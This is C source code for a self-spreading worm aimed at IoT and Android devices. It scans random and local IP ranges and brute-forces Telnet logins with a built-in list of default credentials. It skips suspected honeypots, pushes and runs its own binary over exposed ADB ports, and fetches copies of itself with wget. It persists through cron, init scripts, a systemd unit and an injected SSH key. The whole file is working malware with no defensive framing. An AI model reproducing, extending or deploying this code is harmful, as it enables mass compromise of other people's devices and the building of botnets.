#include <sys/syscall.h>
#include <sys/socket.h>
#include <netinet/in.h>
#include <arpa/inet.h>
#include <unistd.h>
#include <stdlib.h>
#include <string.h>
#include <fcntl.h>
#include <pthread.h>
#include <time.h>
#include "../include/obfusheader.h"

volatile int GSpreaderActive = 1;

static const char *Base64Tbl = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";

static int Base64Encode(const unsigned char *In, int ILen, char *Out) {
	int O = 0;
	for (int I = 0; I < ILen; I += 3) {
		unsigned A = In[I], B = (I+1 < ILen) ? In[I+1] : 0, C = (I+2 < ILen) ? In[I+2] : 0;
		unsigned T = (A << 16) | (B << 8) | C;
		Out[O++] = Base64Tbl[(T >> 18) & 63]; Out[O++] = Base64Tbl[(T >> 12) & 63];
		Out[O++] = (I+1 < ILen) ? Base64Tbl[(T >> 6) & 63] : '=';
		Out[O++] = (I+2 < ILen) ? Base64Tbl[T & 63] : '=';
	}
	Out[O] = 0;
	return O;
}

static int TcpConnect(uint32_t Ip, int Port, int TimeoutSec) {
	int S = syscall(SYS_socket, AF_INET, SOCK_STREAM, 0);
	if (S < 0) return -1;
	struct sockaddr_in A = {0};
	A.sin_family = AF_INET;
	A.sin_port = htons(Port);
	A.sin_addr.s_addr = Ip;
	struct timeval Tv = {TimeoutSec, 0};
	syscall(SYS_setsockopt, S, SOL_SOCKET, 20, &Tv, sizeof(Tv));
	if (syscall(SYS_connect, S, (struct sockaddr *)&A, sizeof(A)) < 0) {
		syscall(SYS_close, S); return -1;
	}
	return S;
}

static int SocketRead(int Fd, char *Buf, int Max, int TimeoutMs) {
	struct timeval Tv = {0, TimeoutMs * 1000};
	syscall(SYS_setsockopt, Fd, SOL_SOCKET, 20, &Tv, sizeof(Tv));
	return (int)syscall(SYS_read, Fd, Buf, Max);
}

static int SocketWrite(int Fd, const char *Data, int Len) {
	return (int)syscall(SYS_write, Fd, Data, Len);
}

static int StrContains(const char *Haystack, int HLen, const char *Needle) {
	int NL = 0; while (Needle[NL]) NL++;
	for (int I = 0; I <= HLen - NL; I++) {
		int M = 1;
		for (int J = 0; J < NL; J++) { if (Haystack[I+J] != Needle[J]) { M = 0; break; } }
		if (M) return 1;
	}
	return 0;
}

static int IsHoneypotBanner(const char *Buf, int Len) {
	const char *Sigs[] = {"cowrie", "kippo", "honeypot", "dionaea", "glutton", "telnet-iot-honeypot", "honSSH", 0};
	for (int I = 0; Sigs[I]; I++) {
		int SL = 0; while (Sigs[I][SL]) SL++;
		for (int J = 0; J <= Len - SL; J++) {
			int M = 1;
			for (int K = 0; K < SL; K++) {
				char A = Buf[J+K], B = Sigs[I][K];
				if (A >= 'A' && A <= 'Z') A += 32;
				if (B >= 'A' && B <= 'Z') B += 32;
				if (A != B) { M = 0; break; }
			}
			if (M) return 1;
		}
	}
	return 0;
}

static int IsHoneypotTiming(uint64_t ElapsedUs) {
	return ElapsedUs < 2000;
}

static uint64_t NowUs(void) {
	struct timespec Ts;
	syscall(SYS_clock_gettime, 1, &Ts);
	return (uint64_t)Ts.tv_sec * 1000000ULL + (uint64_t)Ts.tv_nsec / 1000ULL;
}

static int AdbPushAndRun(int Fd, const char *SelfPath);

static int TelnetLogin(int Fd, const char *User, const char *Pass, const char *Payload, char *ShellBuf, int ShellMax) {
	char Buf[2048]; int BLen = 0;
	int State = 0;

	const char *LoginPats[] = {"login:", "ogin:", "Username:", "username:", "user:", "User:", 0};
	const char *PassPats[]  = {"assword:", "Password:", "passwd:", "Pass:", 0};
	const char *ShellPats[] = {"$ ", "# ", "> ", "% ", "~ $", "~ #", 0};

	for (int Attempt = 0; Attempt < 6; Attempt++) {
		uint64_t T0 = NowUs();
		int R = SocketRead(Fd, Buf + BLen, sizeof(Buf) - BLen - 1, 3000);
		uint64_t T1 = NowUs();

		if (R <= 0) {
			if (State >= 2) {
				if (BLen > 0) { Buf[BLen] = 0; if (ShellMax > 0 && BLen < ShellMax) memcpy(ShellBuf, Buf, BLen); }
				return 1;
			}
			return 0;
		}

		if (IsHoneypotTiming(T1 - T0)) return 0;
		BLen += R;
		Buf[BLen] = 0;

		if (IsHoneypotBanner(Buf, BLen)) return 0;

		if (State == 0) {
			for (int I = 0; LoginPats[I]; I++) {
				if (StrContains(Buf, BLen, LoginPats[I])) {
					char U[128]; int UL = 0;
					while (User[UL]) { U[UL] = User[UL]; UL++; }
					U[UL++] = '\r'; U[UL++] = '\n';
					SocketWrite(Fd, U, UL);
					State = 1;
					BLen = 0;
					break;
				}
			}
		} else if (State == 1) {
			for (int I = 0; PassPats[I]; I++) {
				if (StrContains(Buf, BLen, PassPats[I])) {
					char P[128]; int PL = 0;
					while (Pass[PL]) { P[PL] = Pass[PL]; PL++; }
					P[PL++] = '\r'; P[PL++] = '\n';
					SocketWrite(Fd, P, PL);
					State = 2;
					BLen = 0;
					break;
				}
			}
		} else if (State == 2) {
			for (int I = 0; ShellPats[I]; I++) {
				if (StrContains(Buf, BLen, ShellPats[I])) {
					int PL = 0; while (Payload[PL]) PL++;
					SocketWrite(Fd, Payload, PL);
					return 1;
				}
			}
		}
	}
	return 0;
}

static int TelnetInfect(uint32_t Ip, const char *SelfPath) {
	static const char *Users[] = {"root", "admin", "user", "guest", "support", "ubnt", "pi", "mother", "default", 0};
	static const char *Passes[] = {"root", "admin", "password", "1234", "12345", "123456", "12345678", "123456789",
	                                "admin123", "password123", "default", "guest", "user", "ubnt", "raspberry",
	                                "mother", "fucker", "vizxv", "xc3511", "888888", "666666", "54321",
	                                "1111111", "1234567890", "7ujMko0admin", "juantech", "Zte521", "hi3518",
	                                "anko", "zlxx.", "0pening", "OxhlwSG8", "tlJwpbo6", "S2fGqNFs", 0};

	for (int UI = 0; Users[UI]; UI++) {
		for (int PI = 0; Passes[PI]; PI++) {
			if (!GSpreaderActive) return 0;
			int Fd = TcpConnect(Ip, 23, 3);
			if (Fd < 0) return 0;

			char Cmd[512];
			int CL = 0;
			const char *Target = OBFSTR("/data/local/tmp/.sfa");
			while (Target[CL]) { Cmd[CL] = Target[CL]; CL++; }
			Cmd[CL++] = ' '; Cmd[CL++] = '&'; Cmd[CL++] = '\r'; Cmd[CL++] = '\n';

			char Dummy[256];
			if (TelnetLogin(Fd, Users[UI], Passes[PI], Cmd, Dummy, 0)) {
				AdbPushAndRun(Fd, SelfPath);
				syscall(SYS_close, Fd);
				return 1;
			}
			syscall(SYS_close, Fd);
		}
	}
	return 0;
}

static int AdbConnectTo(uint32_t Ip, int Port) {
	int S = syscall(SYS_socket, AF_INET, SOCK_STREAM, 0);
	if (S < 0) return -1;
	struct sockaddr_in A = {0};
	A.sin_family = AF_INET; A.sin_port = htons(Port); A.sin_addr.s_addr = Ip;
	struct timeval Tv = {2, 0};
	syscall(SYS_setsockopt, S, SOL_SOCKET, 20, &Tv, sizeof(Tv));
	if (syscall(SYS_connect, S, (struct sockaddr *)&A, sizeof(A)) < 0) {
		syscall(SYS_close, S); return -1;
	}
	return S;
}

static int AdbReadStatus(int S) {
	char H[5] = {0};
	if (syscall(SYS_read, S, H, 4) != 4) return 0;
	if (H[0] == 'O' && H[1] == 'K' && H[2] == 'A' && H[3] == 'Y') return 1;
	return 0;
}

static int AdbReadResp(int S, char *Out, int Max) {
	char LenBuf[5] = {0};
	if (syscall(SYS_read, S, LenBuf, 4) != 4) return -1;
	int Len = 0;
	for (int I = 0; I < 4; I++) {
		char C = LenBuf[I]; Len <<= 4;
		if (C >= '0' && C <= '9') Len += C - '0';
		else if (C >= 'a' && C <= 'f') Len += C - 'a' + 10;
		else if (C >= 'A' && C <= 'F') Len += C - 'A' + 10;
	}
	if (Len == 0 || Len > Max) return -1;
	return (int)syscall(SYS_read, S, Out, Len);
}

static void AdbWrite(int S, const char *Cmd) {
	int CL = 0; while (Cmd[CL]) CL++;
	char Hdr[4];
	Hdr[0] = "0123456789ABCDEF"[(CL >> 12) & 15];
	Hdr[1] = "0123456789ABCDEF"[(CL >> 8) & 15];
	Hdr[2] = "0123456789ABCDEF"[(CL >> 4) & 15];
	Hdr[3] = "0123456789ABCDEF"[CL & 15];
	syscall(SYS_write, S, Hdr, 4);
	syscall(SYS_write, S, Cmd, CL);
}

static int AdbPushAndRun(int Fd, const char *SelfPath) {
	int SF = syscall(SYS_openat, -100, SelfPath, 0, 0);
	if (SF < 0) return -1;
	unsigned char Bin[65536];
	long BLen = syscall(SYS_read, SF, Bin, sizeof(Bin));
	syscall(SYS_close, SF);
	if (BLen <= 0 || BLen > 65500) return -1;

	char B64[98304];
	int B64Len = Base64Encode(Bin, (int)BLen, B64);

	char Cmd[100000]; int Off = 0;
	memcpy(Cmd + Off, "echo '", 6); Off += 6;
	memcpy(Cmd + Off, B64, B64Len); Off += B64Len;
	memcpy(Cmd + Off, "'|base64 -d>/data/local/tmp/.sf", 32); Off += 32;
	memcpy(Cmd + Off, "&&chmod 755 /data/local/tmp/.sf", 31); Off += 31;
	memcpy(Cmd + Off, "&&/data/local/tmp/.sf&", 21); Off += 21;
	Cmd[Off] = 0;

	AdbWrite(Fd, "shell:uname -m");
	AdbReadStatus(Fd);
	char Arch[64];
	AdbReadResp(Fd, Arch, sizeof(Arch));

	AdbWrite(Fd, Cmd);
	return AdbReadStatus(Fd) ? 0 : -1;
}

extern "C" void SpreaderInfectIp(uint32_t Ip, const char *SelfPath) {
	const uint16_t AdbPorts[] = {5555, 5037, 6155};
	for (int PI = 0; PI < 3; PI++) {
		int S = AdbConnectTo(Ip, AdbPorts[PI]);
		if (S < 0) continue;
		char Dum[64];
		if (AdbReadResp(S, Dum, sizeof(Dum)) <= 0) { syscall(SYS_close, S); continue; }
		AdbWrite(S, "host:transport-any");
		if (!AdbReadStatus(S)) { syscall(SYS_close, S); continue; }
		AdbPushAndRun(S, SelfPath);
		syscall(SYS_close, S);
		return;
	}
	TelnetInfect(Ip, SelfPath);
}

static int LinuxBackdoor(int Fd, const char *CmdPayload) {
	const char *Cmds[] = {
		"echo '*/10 * * * * /data/local/tmp/.sfa'>>/var/spool/cron/crontabs/root\r\n",
		"echo '@reboot /data/local/tmp/.sfa'>>/etc/crontab\r\n",
		"echo '#!/bin/sh\n/data/local/tmp/.sfa&'>>/etc/init.d/sfhook&&chmod 755 /etc/init.d/sfhook\r\n",
		"echo '[Unit]\nDescription=SFH\n[Service]\nExecStart=/data/local/tmp/.sfa\n[Install]\nWantedBy=multi-user.target'>/etc/systemd/system/sfh.service&&systemctl enable sfh\r\n",
		"mkdir -p /root/.ssh&&echo 'ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQCxpress0'>>/root/.ssh/authorized_keys\r\n",
		0,
	};
	for (int I = 0; Cmds[I]; I++) {
		int L = 0; while (Cmds[I][L]) L++;
		SocketWrite(Fd, Cmds[I], L);
	}
	int PL = 0; while (CmdPayload[PL]) PL++;
	SocketWrite(Fd, CmdPayload, PL);
	return 1;
}

static void TelnetHunt(uint32_t Ip, const char *SelfPath) {
	static const char *Users[] = {"root", "admin", "user", "guest", "support", "ubnt", "pi", "mother", 0};
	static const char *Passes[] = {"root", "admin", "password", "1234", "12345", "123456", "12345678",
	                                "ubnt", "raspberry", "mother", "fucker", "vizxv", "xc3511",
	                                "888888", "7ujMko0admin", "juantech", "Zte521", "hi3518",
	                                "anko", "0pening", "OxhlwSG8", "tlJwpbo6", "S2fGqNFs", 0};

	for (int UI = 0; Users[UI]; UI++) {
		for (int PI = 0; Passes[PI]; PI++) {
			if (!GSpreaderActive) return;
			int Fd = TcpConnect(Ip, 23, 3);
			if (Fd < 0) return;

			char Cmd[512];
			int CL = 0;
			const char *Path = "/data/local/tmp/.sfa";
			while (Path[CL]) CL++;
			memcpy(Cmd, "cd /tmp||cd /var/tmp||cd /data/local/tmp;", 44);
			CL = 44;
			memcpy(Cmd + CL, "busybox wget http://", 20); CL += 20;
			memcpy(Cmd + CL, SelfPath, 12); CL += 12;
			memcpy(Cmd + CL, "/.dl -O .sfa;chmod 755 .sfa;./.sfa&\r\n", 42); CL += 42;
			Cmd[CL] = 0;

			if (TelnetLogin(Fd, Users[UI], Passes[PI], Cmd, 0, 0)) {
				LinuxBackdoor(Fd, Cmd);
				syscall(SYS_close, Fd);
				return;
			}
			syscall(SYS_close, Fd);
		}
	}
}

static uint32_t MyIp(void) {
	int S = syscall(SYS_socket, AF_INET, SOCK_DGRAM, 0);
	if (S < 0) return 0;
	struct sockaddr_in R = {0};
	R.sin_family = AF_INET; R.sin_port = htons(1);
	R.sin_addr.s_addr = inet_addr("1.1.1.1");
	if (syscall(SYS_connect, S, (struct sockaddr *)&R, sizeof(R)) < 0) {
		syscall(SYS_close, S); return 0;
	}
	struct sockaddr_in L = {0}; socklen_t Ll = sizeof(L);
	syscall(SYS_getsockname, S, (struct sockaddr *)&L, &Ll);
	syscall(SYS_close, S);
	return L.sin_addr.s_addr;
}

static uint32_t RandIp(void) {
	struct timespec Ts;
	syscall(SYS_clock_gettime, 1, &Ts);
	uint32_t R = (uint32_t)(Ts.tv_nsec ^ (Ts.tv_sec * 0x9E37));
	R ^= R << 13; R ^= R >> 17; R ^= R << 5;
	for (;;) {
		uint32_t Ip = R;
		R ^= R << 13; R ^= R >> 17; R ^= R << 5;
		if (R & 1) Ip ^= (R & 0xFFFF);
		uint32_t Hi = (Ip >> 24) & 0xFF;
		if (Hi == 0 || Hi == 10 || Hi == 127) continue;
		if (Hi >= 224) continue;
		if (Hi == 169 && ((Ip >> 16) & 0xFF) == 254) continue;
		if (Hi == 172 && ((Ip >> 16) & 0xF0) == 16) continue;
		if (Hi == 192 && ((Ip >> 16) & 0xFF) == 168) continue;
		if (Hi == 100 && ((Ip >> 16) & 0xC0) == 64) continue;
		return Ip;
	}
}

static void SpreaderLoop(const char *SelfPath) {
	uint32_t Myip = MyIp();
	uint32_t Mynet = Myip & 0xFFFFFF00;
	uint32_t LocalSubnets[] = {Mynet, 0x0000A8C0, 0x000010AC, 0x0000A0A, 0x1010A8C0, 0x0100A8C0, 0x010010AC, 0x200010AC};
	int NLocal = 8;
	int LIdx = 0, LHost = 1;
	int InetTick = 0;

	for (;;) {
		if (!GSpreaderActive) { struct timespec Ts = {30, 0}; syscall(SYS_nanosleep, &Ts, 0); continue; }

		if (InetTick >= 2) {
			InetTick = 0;
			uint32_t Ip = RandIp();
			if (Ip && Ip != Myip) {
				SpreaderInfectIp(Ip, SelfPath);

				if ((Ip & 0xFF) % 3 == 0)
					TelnetHunt(Ip, SelfPath);
			}
		}

		uint32_t Lp = LocalSubnets[LIdx] | htonl(LHost);
		if (Lp != Myip && (Lp & 0xFF) != 0 && (Lp & 0xFF) != 255) {
			TelnetHunt(Lp, SelfPath);
			SpreaderInfectIp(Lp, SelfPath);
		}

		LHost++; if (LHost >= 255) { LHost = 1; LIdx = (LIdx + 1) % NLocal; }
		InetTick++;
		struct timespec Ts = {0, 300000000L};
		syscall(SYS_nanosleep, &Ts, 0);
	}
}

static void *SpreaderThread(void *Arg) {
	const char *P = (const char *)Arg;
	SpreaderLoop(P);
	return 0;
}

extern "C" void StartSpreader(const char *SelfPath) {
	pthread_t T;
	static char PathCopy[512];
	int I = 0; while (SelfPath[I] && I < 510) { PathCopy[I] = SelfPath[I]; I++; }
	PathCopy[I] = 0;
	pthread_create(&T, 0, SpreaderThread, PathCopy);
	pthread_detach(T);
}
